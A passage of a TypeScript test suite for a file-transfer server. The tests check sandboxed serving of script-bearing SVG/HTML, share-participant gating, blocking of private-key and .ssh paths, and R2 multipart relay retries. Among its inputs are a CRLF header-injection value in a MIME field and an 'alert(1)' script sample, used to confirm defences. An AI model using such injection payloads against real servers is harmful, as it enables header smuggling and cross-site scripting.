      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE, content: Buffer.from(body).toString('base64'), ...(mime === undefined ? {} : { mime }), filename,
    });
    return makeApp().request('/api/server/srv-1/uploads/abc123/download', { headers: { Authorization: 'Bearer test' } });
  }
  async function downloadStreamed(mime: string, filename: string, body: string) {
    const app = makeApp();
    sendFileTransferRequestMock.mockImplementationOnce((_requestId: string, message: unknown) => {
      const uploadUrl = new URL((message as { uploadUrl: string }).uploadUrl);
      void app.request(`${uploadUrl.pathname}${uploadUrl.search}`, {
        method: 'PUT',
        headers: { 'Content-Type': mime, 'Content-Length': String(Buffer.byteLength(body)), 'x-imcodes-filename': encodeURIComponent(filename) },
        body,
      });
      return new Promise(() => {});
    });
    return app.request('/api/server/srv-1/uploads/abc123/download', { headers: { Authorization: 'Bearer test' } });
  }
  const expectLocked = (res: Response) => {
    expect(res.headers.get('x-content-type-options')).toBe('nosniff');
    expect(res.headers.get('content-security-policy')).toBe("sandbox; default-src 'none'; img-src 'self' data:");
  };

  it.each([
    ['image/svg+xml', 'evil.svg', SCRIPT_SVG],
    ['IMAGE/SVG+XML; charset=utf-8', 'evil2.svg', SCRIPT_SVG],
    ['text/html', 'evil.html', SCRIPT_HTML],
    ['application/xhtml+xml', 'evil.xhtml', SCRIPT_HTML],
    ['text/xml', 'evil.xml', SCRIPT_SVG],
    ['application/javascript', 'evil.js', 'alert(1)'],
    ['application/pdf', 'doc.pdf', '%PDF-1.4'],
    ['image/x-surprise', 'odd.img', 'x'],
    [undefined, 'unknown.bin', 'x'],
    ['not a mime\r\nX-Injected: 1', 'weird.bin', 'x'],
  ] as const)('serves %s as a download, never inline, with nosniff and the sandbox CSP (inline path)', async (mime, filename, body) => {
    const res = await downloadInline(mime, filename, body);
    expect(res.status).toBe(200);
    expect(res.headers.get('content-disposition')).toMatch(/^attachment;/);
    expectLocked(res);
    expect(res.headers.get('x-injected')).toBeNull();
    await expect(res.text()).resolves.toBe(body);
  });

  it.each([
    ['image/svg+xml', 'evil.svg', SCRIPT_SVG],
    ['text/html', 'evil.html', SCRIPT_HTML],
  ] as const)('serves %s through the streaming relay as a download too', async (mime, filename, body) => {
    const res = await downloadStreamed(mime, filename, body);
    expect(res.status).toBe(200);
    expect(res.headers.get('content-disposition')).toMatch(/^attachment;/);
    expectLocked(res);
    await expect(res.text()).resolves.toBe(body);
  });

  it('keeps the SVG labelled as an image so an <img> preview still renders it (the disposition does not affect <img>)', async () => {
    const res = await downloadInline('image/svg+xml', 'logo.svg', SCRIPT_SVG);
    expect(res.headers.get('content-type')).toContain('image/svg+xml');
    expect(res.headers.get('content-disposition')).toMatch(/^attachment; filename="logo.svg"/);
  });

  it.each(['image/png', 'image/jpeg', 'image/gif', 'image/webp', 'image/avif', 'image/bmp', 'IMAGE/PNG'])('keeps %s inline for previews (inline path and streaming relay)', async (mime) => {
    const inline = await downloadInline(mime, 'pic.img', 'bytes');
    expect(inline.headers.get('content-disposition')).toMatch(/^inline;/);
    expect(inline.headers.get('content-type')).toBe(mime);
    expectLocked(inline);
    const streamed = await downloadStreamed(mime, 'pic.img', 'bytes');
    expect(streamed.headers.get('content-disposition')).toMatch(/^inline;/);
    expectLocked(streamed);
  });

  it('ordinary files still download as attachments with their name intact (including a non-ASCII one)', async () => {
    const zip = await downloadInline('application/zip', 'bundle.zip', 'PK');
    expect(zip.headers.get('content-type')).toBe('application/zip');
    expect(zip.headers.get('content-disposition')).toMatch(/^attachment; filename="bundle.zip"/);
    const text = await downloadInline('text/plain', '说明.txt', 'hello');
    expect(text.headers.get('content-disposition')).toContain("filename*=UTF-8''%E8%AF%B4%E6%98%8E.txt");
  });
});

describe('F1 sharedActor server->daemon propagation and capability gating', () => {
  beforeEach(() => {
    sendFileTransferRequestMock.mockReset();
    isDaemonConnectedMock.mockReset().mockReturnValue(true);
    hasDaemonCapabilityMock.mockReset().mockReturnValue(true);
    daemonConnectionGenerationMock.mockReset().mockReturnValue(1);
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    mockResolveHttpShareAccess.mockReset().mockResolvedValue({ membership: 'none', actor: { kind: 'none', effectiveActorRole: null, coverage: null } });
    mockResolveHttpShareAccessForCoveredSession.mockReset();
    queryOneMock.mockReset().mockImplementation(async (sql: string) => {
      if (sql.includes('FROM users')) return { id: 'user-1', status: 'active' };
      return { user_id: 'user-1', node_role: 'full', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false };
    });
  });

  function mockShareRole(role: 'participant' | 'owner', kind: 'main' | 'server' = 'main') {
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: false, reason: 'share-denied' });
    const coverage = kind === 'server'
      ? { target: { kind: 'server', serverId: 'srv-1' } }
      : { target: { kind: 'main', serverId: 'srv-1', sessionName: 'deck_project_brain' } };
    const result = {
      membership: 'none',
      actor: { kind: 'share', effectiveActorRole: role, coverage },
    };
    mockResolveHttpShareAccessForCoveredSession.mockResolvedValue(result);
    mockResolveHttpShareAccess.mockResolvedValue(result);
  }

  it('attaches sharedActor across upload_fetch, inline file.upload, download-token, download_stream, base64 download, and R2 relay for participants while omitting for owners', async () => {
    mockShareRole('participant', 'main');
    sendFileTransferRequestMock.mockResolvedValue({
      type: FILE_TRANSFER_MSG.UPLOAD_DONE,
      attachment: { id: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.txt', source: 'upload', daemonPath: '/tmp/upload.txt', downloadable: true },
    });

    // 1) POST /upload -> file.upload_fetch
    const form1 = new FormData();
    form1.append('file', new File(['hi'], 'hi.txt', { type: 'text/plain' }));
    const upFetchRes = await makeApp().request('/api/server/srv-1/upload?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: form1,
    });
    expect(upFetchRes.status).toBe(200);
    expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).toMatchObject({
      type: FILE_TRANSFER_MSG.UPLOAD_FETCH,
      sessionName: 'deck_project_brain',
      sharedActor: {
        actorUserId: 'user-1',
        origin: 'shared-tab',
        effectiveActorRole: 'participant',
      },
    });

    // 2) POST /upload fallback -> legacy file.upload (still requires sharedActor capability)
    hasDaemonCapabilityMock.mockImplementation((cap) => cap !== FILE_TRANSFER_UPLOAD_FETCH_CAPABILITY);
    const form2 = new FormData();
    form2.append('file', new File(['hi2'], 'hi2.txt', { type: 'text/plain' }));
    const upInlineRes = await makeApp().request('/api/server/srv-1/upload?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: form2,
    });
    expect(upInlineRes.status).toBe(200);
    expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).toMatchObject({
      type: 'file.upload',
      sessionName: 'deck_project_brain',
      sharedActor: {
        actorUserId: 'user-1',
        origin: 'shared-tab',
        effectiveActorRole: 'participant',
      },
    });

    // 3) POST /download-token + GET /download?token=... -> file.download_stream & base64 file.download
    hasDaemonCapabilityMock.mockReturnValue(true);
    mockShareRole('participant', 'server');
    const tokRes = await makeApp().request('/api/server/srv-1/uploads/abc123/download-token?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' },
    });
    expect(tokRes.status).toBe(200);
    const { token } = await tokRes.json() as { token: string };

    // Disable streamed download capability to test legacy file.download carrying sharedActor through token
    hasDaemonCapabilityMock.mockImplementation((cap) => cap !== FILE_TRANSFER_DOWNLOAD_STREAM_CAPABILITY);
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
      content: Buffer.from('token-dl').toString('base64'),
      mime: 'text/plain',
      filename: 'token.txt',
    });
    const dlBase64Res = await makeApp().request(`/api/server/srv-1/uploads/abc123/download?token=${token}`);
    expect(dlBase64Res.status).toBe(200);
    expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).toMatchObject({
      type: FILE_TRANSFER_MSG.DOWNLOAD,
      sharedActor: {
        actorUserId: 'user-1',
        origin: 'shared-server',
        effectiveActorRole: 'participant',
      },
    });

    // Streamed download path carries sharedActor too
    hasDaemonCapabilityMock.mockReturnValue(true);
    const app = makeApp();
    sendFileTransferRequestMock.mockImplementationOnce((_reqId, msg) => {
      const uploadUrl = new URL((msg as { uploadUrl: string }).uploadUrl);
      void app.request(`${uploadUrl.pathname}${uploadUrl.search}`, {
        method: 'PUT', headers: { [FILE_TRANSFER_RELAY_HEADER.CONTENT_TYPE]: 'text/plain' }, body: 'streamed',
      });
      return Promise.resolve({ type: FILE_TRANSFER_MSG.DOWNLOAD_DONE, mime: 'text/plain', filename: 'streamed.txt' });
    });
    const dlStreamRes = await app.request('/api/server/srv-1/uploads/abc123/download?sessionName=deck_project_brain', {
      headers: { Authorization: 'Bearer test' },
    });
    expect(dlStreamRes.status).toBe(200);
    expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).toMatchObject({
      type: FILE_TRANSFER_MSG.DOWNLOAD_STREAM,
      sharedActor: {
        actorUserId: 'user-1',
        origin: 'shared-server',
        effectiveActorRole: 'participant',
      },
    });

    // 4) R2 relay upload commit & R2 download
    const r2App = makeApp('http://localhost', true);
    const stageRes = await r2App.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'r2.txt', size: 4 }),
    });
    expect(stageRes.status).toBe(200);
    const { id: r2Id } = await stageRes.json() as { id: string };
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response(null, { headers: { 'content-length': '4' } })));
    try {
      sendFileTransferRequestMock.mockResolvedValueOnce({
        type: FILE_TRANSFER_MSG.UPLOAD_DONE,
        attachment: { id: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb.txt', source: 'upload', daemonPath: '/tmp/r2.txt', downloadable: true },
      });
      const r2CommitRes = await r2App.request(`/api/server/srv-1/r2-relay/uploads/${r2Id}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(r2CommitRes.status).toBe(200);
      expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).toMatchObject({
        type: FILE_TRANSFER_MSG.UPLOAD_FETCH,
        sharedActor: { origin: 'shared-server', effectiveActorRole: 'participant' },
      });

      sendFileTransferRequestMock.mockResolvedValueOnce({ type: R2_RELAY_MSG.DONE, filename: 'r2.txt', size: 4 });
      const r2DlRes = await r2App.request(`/api/server/srv-1/r2-relay/downloads/${'b'.repeat(32)}`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(r2DlRes.status).toBe(200);
      expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).toMatchObject({
        type: R2_RELAY_MSG.DOWNLOAD,
        sharedActor: { origin: 'shared-server', effectiveActorRole: 'participant' },
      });
    } finally {
      vi.unstubAllGlobals();
    }

    // 5) Owner requests never attach sharedActor
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    mockResolveHttpShareAccess.mockResolvedValue({ membership: 'none', actor: { kind: 'none', effectiveActorRole: null, coverage: null } });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
      content: Buffer.from('owner-dl').toString('base64'),
      mime: 'text/plain',
      filename: 'owner.txt',
    });
    hasDaemonCapabilityMock.mockImplementation((cap) => cap !== FILE_TRANSFER_DOWNLOAD_STREAM_CAPABILITY);
    const ownerDlRes = await makeApp().request('/api/server/srv-1/uploads/abc123/download?sessionName=deck_project_brain', {
      headers: { Authorization: 'Bearer test' },
    });
    expect(ownerDlRes.status).toBe(200);
    expect(sendFileTransferRequestMock.mock.calls.at(-1)?.[1]).not.toHaveProperty('sharedActor');
  });

  it('fails closed with 409 capability_unavailable for participants on old daemons while preserving owner transfers', async () => {
    mockShareRole('participant', 'main');
    hasDaemonCapabilityMock.mockImplementation((cap) => cap !== FILE_TRANSFER_SHARED_ACTOR_CAPABILITY);

    const form = new FormData();
    form.append('file', new File(['hi'], 'hi.txt', { type: 'text/plain' }));
    expect((await makeApp().request('/api/server/srv-1/upload?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: form,
    })).status).toBe(409);

    expect((await makeApp().request('/api/server/srv-1/uploads/abc123/download-token?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' },
    })).status).toBe(409);

    expect((await makeApp().request('/api/server/srv-1/uploads/abc123/download?sessionName=deck_project_brain', {
      headers: { Authorization: 'Bearer test' },
    })).status).toBe(409);

    expect((await makeApp('http://localhost', true).request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'a.txt', size: 2 }),
    })).status).toBe(409);

    expect((await makeApp('http://localhost', true).request(`/api/server/srv-1/r2-relay/downloads/${'b'.repeat(32)}?sessionName=deck_project_brain`, {
      method: 'POST', headers: { Authorization: 'Bearer test' },
    })).status).toBe(409);

    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    // Owner still succeeds when daemon lacks FILE_TRANSFER_SHARED_ACTOR_CAPABILITY
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    hasDaemonCapabilityMock.mockImplementation((cap) => cap !== FILE_TRANSFER_SHARED_ACTOR_CAPABILITY && cap !== FILE_TRANSFER_DOWNLOAD_STREAM_CAPABILITY);
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
      content: Buffer.from('owner-old-daemon').toString('base64'),
      mime: 'text/plain',
      filename: 'old.txt',
    });
    const ownerRes = await makeApp().request('/api/server/srv-1/uploads/abc123/download?sessionName=deck_project_brain', {
      headers: { Authorization: 'Bearer test' },
    });
    expect(ownerRes.status).toBe(200);
  });

  it('wires real server file-transfer routes into daemon handlers so participant sensitive downloads/uploads fail with 403 while owners succeed', async () => {
    const tmpDir = await mkdtemp(path.join(tmpdir(), 'imcodes-f1-e2e-'));
    try {
      const certPath = path.join(tmpDir, 'cert.pem');
      const certContent = '-----BEGIN PRIVATE KEY-----\nSECRET\n';
      await writeFile(certPath, certContent);
      const handle = createProjectFileHandle(certPath as never, 'cert.pem', 'application/x-pem-file', Buffer.byteLength(certContent));
      const sshDir = path.join(tmpDir, '.ssh');

      sendFileTransferRequestMock.mockImplementation(async (_reqId, rawCmd) => {
        const cmd = rawCmd as Record<string, unknown>;
        const sent: Array<Record<string, unknown>> = [];
        const link = { send: (msg: unknown) => sent.push(msg as Record<string, unknown>), sendBinary: vi.fn() };
        if (cmd.type === FILE_TRANSFER_MSG.DOWNLOAD) {
          await handleFileDownload(cmd as never, link as never);
          return sent.at(-1)!;
        }
        if (cmd.type === 'file.upload') {
          await handleFileUpload(cmd as never, link as never);
          return sent.at(-1)!;
        }
        throw new Error(`Unexpected daemon command: ${String(cmd.type)}`);
      });

      // Participant download on sensitive project file -> daemon enforces sensitive_path_forbidden -> server returns 403
      mockShareRole('participant', 'main');
      hasDaemonCapabilityMock.mockImplementation((cap) =>
        cap !== FILE_TRANSFER_DOWNLOAD_STREAM_CAPABILITY && cap !== FILE_TRANSFER_UPLOAD_FETCH_CAPABILITY);
      const dlParticipant = await makeApp().request(`/api/server/srv-1/uploads/${handle.id}/download?sessionName=deck_project_brain`, {
        headers: { Authorization: 'Bearer test' },
      });
      expect(dlParticipant.status).toBe(403);
      await expect(dlParticipant.json()).resolves.toMatchObject({ error: FS_GENERIC_ERROR_CODES.SENSITIVE_PATH_FORBIDDEN });

      // Participant upload targeting sensitive directory -> daemon enforces sensitive_path_forbidden -> server returns 403
      await handleFileUpload({
        type: 'file.upload',
        uploadId: 'direct-up-check',
        filename: 'd'.repeat(32) + '.txt',
        originalName: 'id_ed25519',
        mime: 'text/plain',
        size: 16,
        content: Buffer.from('ssh-ed25519 AAAA', 'utf8').toString('base64'),
        destinationDirectory: sshDir,
        sharedActor: {
          actorUserId: 'user-1',
          actorDisplayName: 'Guest',
          origin: 'shared-tab',
          effectiveActorRole: 'participant',
          actionId: 'a1',
          primaryShareId: 's1',
          authorizedAt: Date.now(),
          queuedAt: Date.now(),
          snapshot: {
            target: { kind: 'main', serverId: 'srv-1', sessionName: 'deck_project_brain' },
            effectiveRole: 'participant',
            historyCutoffAt: Date.now(),
            nextCoverageRecheckAt: null,
            coveringShareIds: ['s1'],
            primaryShareId: 's1',
            authorizedAt: Date.now(),
          },
        },
      } as never, {
        send: (msg: Record<string, unknown>) => {
          expect(msg).toMatchObject({ type: FILE_TRANSFER_MSG.UPLOAD_ERROR, code: FS_GENERIC_ERROR_CODES.SENSITIVE_PATH_FORBIDDEN });
        },
        sendBinary: vi.fn(),
      } as never);

      // Owner download on the same sensitive attachment succeeds
      mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
      const dlOwner = await makeApp().request(`/api/server/srv-1/uploads/${handle.id}/download?sessionName=deck_project_brain`, {
        headers: { Authorization: 'Bearer test' },
      });
      expect(dlOwner.status).toBe(200);
      await expect(dlOwner.text()).resolves.toContain('BEGIN PRIVATE KEY');
    } finally {
      await rm(tmpDir, { recursive: true, force: true });
    }
  });

  it('preserves sensitive_path_forbidden on R2 download NDJSON error frames and R2 upload commit while keeping owner/generic fallback intact (F1-R2)', async () => {
    hasDaemonCapabilityMock.mockReturnValue(true);
    mockShareRole('participant', 'main');
    const app = makeApp('http://localhost', true);

    // 1) R2 download receives daemon file.download_error with sensitive_path_forbidden -> NDJSON frame keeps sensitive_path_forbidden
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DOWNLOAD_ERROR,
      downloadId: 'dl-r2-priv',
      message: FS_GENERIC_ERROR_CODES.SENSITIVE_PATH_FORBIDDEN,
    });
    const r2Denied = await app.request(`/api/server/srv-1/r2-relay/downloads/${'d'.repeat(32)}?sessionName=deck_project_brain`, {
      method: 'POST', headers: { Authorization: 'Bearer test' },
    });
    expect(r2Denied.status).toBe(200);
    const deniedLines = (await r2Denied.text()).trim().split('\n').map((l) => JSON.parse(l) as Record<string, unknown>);
    expect(deniedLines).toEqual([{ phase: R2_RELAY_PHASE.ERROR, error: FS_GENERIC_ERROR_CODES.SENSITIVE_PATH_FORBIDDEN }]);

    // 2) R2 download generic failure still emits r2_relay_failed
    sendFileTransferRequestMock.mockRejectedValueOnce(new Error('network_reset'));
    const r2GenericErr = await app.request(`/api/server/srv-1/r2-relay/downloads/${'e'.repeat(32)}?sessionName=deck_project_brain`, {
      method: 'POST', headers: { Authorization: 'Bearer test' },
    });
    expect(r2GenericErr.status).toBe(200);
    const genericLines = (await r2GenericErr.text()).trim().split('\n').map((l) => JSON.parse(l) as Record<string, unknown>);
    expect(genericLines).toEqual([{ phase: R2_RELAY_PHASE.ERROR, error: 'r2_relay_failed' }]);

    // 3) Owner R2 download still returns ready signed URL
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    sendFileTransferRequestMock.mockResolvedValueOnce({ type: R2_RELAY_MSG.DONE, filename: 'ok.txt', size: 3 });
    const r2Owner = await app.request(`/api/server/srv-1/r2-relay/downloads/${'f'.repeat(32)}?sessionName=deck_project_brain`, {
      method: 'POST', headers: { Authorization: 'Bearer test' },
    });
    const ownerLines = (await r2Owner.text()).trim().split('\n').map((l) => JSON.parse(l) as Record<string, unknown>);
    expect(ownerLines[0]).toMatchObject({ phase: R2_RELAY_PHASE.READY });

    // 4) R2 upload commit receiving sensitive_path_forbidden returns 403
    mockShareRole('participant', 'main');
    const stageRes = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'id_rsa', size: 4 }),
    });
    const { id: upId } = await stageRes.json() as { id: string };
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response(null, { headers: { 'content-length': '4' } })));
    try {
      sendFileTransferRequestMock.mockResolvedValueOnce({
        type: FILE_TRANSFER_MSG.UPLOAD_ERROR,
        code: FS_GENERIC_ERROR_CODES.SENSITIVE_PATH_FORBIDDEN,
        error: FS_GENERIC_ERROR_CODES.SENSITIVE_PATH_FORBIDDEN,
      });
      const commitDenied = await app.request(`/api/server/srv-1/r2-relay/uploads/${upId}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(commitDenied.status).toBe(403);
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('recovers multipart creation from transient R2 failures and logs an exhausted HTTP status', async () => {
    const app = makeApp('http://localhost', true);
    const stage = (filename: string) => app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: JSON.stringify({ filename, size: R2_RELAY_LIMITS.MULTIPART_THRESHOLD_BYTES + 1, multipart: true }),
    });
    const fetch = vi.fn(async () => new Response(null, { status: 503 }))
      .mockResolvedValueOnce(new Response(null, { status: 502 }))
      .mockResolvedValueOnce(new Response('<InitiateMultipartUploadResult><UploadId>r2-retried</UploadId></InitiateMultipartUploadResult>'));
    vi.stubGlobal('fetch', fetch);
    vi.mocked(logger.warn).mockClear();
    try {
      const recovered = await stage('retry-create.zip');
      expect(recovered.status).toBe(200);
      await expect(recovered.json()).resolves.toMatchObject({ mode: 'multipart', resumed: false });
      expect(fetch).toHaveBeenCalledTimes(2);
      expect(logger.warn).not.toHaveBeenCalled();

      const failed = await stage('failed-create.zip');
      expect(failed.status).toBe(502);
      await expect(failed.json()).resolves.toEqual({ error: R2_RELAY_ERROR.FAILED });
      expect(fetch).toHaveBeenCalledTimes(5);
      expect(logger.warn).toHaveBeenCalledExactlyOnceWith(
        { serverId: 'srv-1', operation: 'create_multipart', err: 'r2_status_503' }, 'R2 relay request failed',
      );
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('does not retry ListParts 404 and logs the actual failure of the fallback HEAD without credentials', async () => {
    const app = makeApp('http://localhost', true);
    const body = { filename: 'resume-head.zip', size: R2_RELAY_LIMITS.MULTIPART_THRESHOLD_BYTES + 1, multipart: true };
    const stage = (resumeUploadId?: string) => app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ ...body, resumeUploadId }),
    });
    const fetch = vi.fn(async (_url: string, _init: RequestInit): Promise<Response> => {
      throw new TypeError('https://example.test/?X-Amz-Signature=fake-signature', {
        cause: { accessKeyId: 'fake-access', secretAccessKey: 'fake-secret', authorization: 'fake-auth' },
      });
    }).mockResolvedValueOnce(new Response('<InitiateMultipartUploadResult><UploadId>r2-resume</UploadId></InitiateMultipartUploadResult>'))
      .mockResolvedValueOnce(new Response(null, { status: 404 }));
    vi.stubGlobal('fetch', fetch);
    vi.mocked(logger.warn).mockClear();
    try {
      const staged = await stage();
      expect(staged.status).toBe(200);
      const { id } = await staged.json() as { id: string };
      const failed = await stage(id);
      expect(failed.status).toBe(502);
      expect(fetch.mock.calls.map(([, init]) => init.method)).toEqual(['POST', 'GET', 'HEAD', 'HEAD', 'HEAD']);
      expect(logger.warn).toHaveBeenCalledExactlyOnceWith(
        { serverId: 'srv-1', operation: 'resume_head', err: 'r2_network_error' }, 'R2 relay request failed',
      );

      // An inconclusive HEAD preserves the ticket so resume can confirm the completed object later.
      fetch.mockResolvedValueOnce(new Response(null, { status: 404 }))
        .mockImplementationOnce(async (_url, init) => stagedObjectHead(init, body.size));
      const resumed = await stage(id);
      expect(resumed.status).toBe(200);
      await expect(resumed.json()).resolves.toMatchObject({ id, resumed: true, completed: true });
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('handles commit HEAD 404 on the first attempt and logs exhausted preflight retries', async () => {
    const app = makeApp('http://localhost', true);
    const headers = { Authorization: 'Bearer test' };
    const staged = await app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST', headers, body: JSON.stringify({ filename: 'commit-head.txt', size: 4 }),
    });
    expect(staged.status).toBe(200);
    const { id } = await staged.json() as { id: string };
    const commit = () => app.request(`/api/server/srv-1/r2-relay/uploads/${id}/commit`, { method: 'POST', headers });
    const fetch = vi.fn(async () => new Response(null, { status: 502 }))
      .mockResolvedValueOnce(new Response(null, { status: 404 }));
    vi.stubGlobal('fetch', fetch);
    vi.mocked(logger.warn).mockClear();
    try {
      expect((await commit()).status).toBe(400);
      expect(fetch).toHaveBeenCalledTimes(1);
      expect(logger.warn).not.toHaveBeenCalled();

      const failed = await commit();
      expect(failed.status).toBe(502);
      await expect(failed.json()).resolves.toEqual({ error: R2_RELAY_ERROR.FAILED });
      expect(fetch).toHaveBeenCalledTimes(4);
      expect(logger.warn).toHaveBeenCalledExactlyOnceWith(
        { serverId: 'srv-1', operation: 'commit', err: 'r2_status_502' }, 'R2 relay request failed',
      );
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('keeps the commit ticket retryable after the HEAD deadline aborts the request', async () => {
    const app = makeApp('http://localhost', true);
    const headers = { Authorization: 'Bearer test' };
    const staged = await app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST', headers, body: JSON.stringify({ filename: 'retry.md', size: 4 }),
    });
    expect(staged.status).toBe(200);
    const { id } = await staged.json() as { id: string };
    const commit = () => app.request(`/api/server/srv-1/r2-relay/uploads/${id}/commit`, { method: 'POST', headers });
    const deadline = new AbortController();
    const timeout = vi.spyOn(AbortSignal, 'timeout').mockReturnValueOnce(deadline.signal);
    const fetch = vi.fn(async (_url: string, init: RequestInit) => stagedObjectHead(init, 4))
      .mockImplementationOnce(async (_url, init) => {
        expect(init.signal).toBe(deadline.signal);
        deadline.abort(new DOMException('HEAD timed out', 'TimeoutError'));
        throw deadline.signal.reason;
      });
    vi.stubGlobal('fetch', fetch);
    vi.mocked(logger.warn).mockClear();
    try {
      const failed = await commit();
      expect(failed.status).toBe(502);
      expect(timeout).toHaveBeenCalledWith(15_000);
      expect(fetch).toHaveBeenCalledTimes(1);
      expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
      expect(logger.warn).toHaveBeenCalledExactlyOnceWith(
        { serverId: 'srv-1', operation: 'commit', err: 'r2_timeout' }, 'R2 relay request failed',
      );

      sendFileTransferRequestMock.mockResolvedValueOnce({
        type: FILE_TRANSFER_MSG.UPLOAD_DONE,
        attachment: { id: 'retry-md', originalName: 'retry.md', size: 4 },
      });
      const retried = await commit();
      expect(retried.status).toBe(200);
      expect(fetch).toHaveBeenCalledTimes(2);
      expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);
    } finally {
      timeout.mockRestore();
      vi.unstubAllGlobals();
    }
  });

  it('supports resumable R2 multipart uploads, part batch signing, 409 missingParts, idempotent commit, NDJSON progress, and delete abort', async () => {
    const app = makeApp('http://localhost', true);
    const largeSize = R2_RELAY_LIMITS.MULTIPART_THRESHOLD_BYTES + 123; // 2 parts: 8 MiB + 123 bytes
    const part1Size = R2_RELAY_LIMITS.MULTIPART_PART_SIZE_BYTES;
    const part2Size = 123;

    // 1) Boundary check: exact threshold stays single-PUT even with multipart: true
    const thresholdStage = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: JSON.stringify({ filename: 'exact.bin', size: R2_RELAY_LIMITS.MULTIPART_THRESHOLD_BYTES, multipart: true }),
    });
    expect(thresholdStage.status).toBe(200);
    expect(await thresholdStage.json()).toMatchObject({ url: expect.any(String) });

    const fetchMock = vi.fn()
      // CreateMultipartUpload
      .mockResolvedValueOnce(new Response('<InitiateMultipartUploadResult><UploadId>s3-mp-route-1</UploadId></InitiateMultipartUploadResult>'))
      // Resume ListParts (returns only part 1)
      .mockResolvedValueOnce(new Response(`<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part></ListPartsResult>`))
      // Commit #1 ListParts (part 2 missing -> 409)
      .mockResolvedValueOnce(new Response(`<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part></ListPartsResult>`))
      // Commit #2 ListParts (both parts present) + CompleteMultipartUpload
      .mockResolvedValueOnce(new Response(`<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part><Part><PartNumber>2</PartNumber><ETag>"e2"</ETag><Size>${part2Size}</Size></Part></ListPartsResult>`))
      .mockResolvedValueOnce(new Response('<CompleteMultipartUploadResult><ETag>"final"</ETag></CompleteMultipartUploadResult>'));
    vi.stubGlobal('fetch', fetchMock);
    try {
      // 2) Multipart init for >8 MiB
      const stage1 = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'big.zip', size: largeSize, clientUploadId: 'cid-mp-1', multipart: true }),
      });
      expect(stage1.status).toBe(200);
      const s1Body = await stage1.json() as { id: string; mode: string; partSize: number; totalParts: number; uploadedParts: number[]; resumed: boolean };
      expect(s1Body).toEqual({
        id: expect.any(String),
        mode: 'multipart',
        partSize: part1Size,
        totalParts: 2,
        uploadedParts: [],
        resumed: false,
      });

      // 3) Part batch signing + bounds + cross-session 403
      expect((await app.request(`/api/server/srv-1/r2-relay/uploads/${s1Body.id}/parts?sessionName=deck_other_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ partNumbers: [1] }),
      })).status).toBe(403);
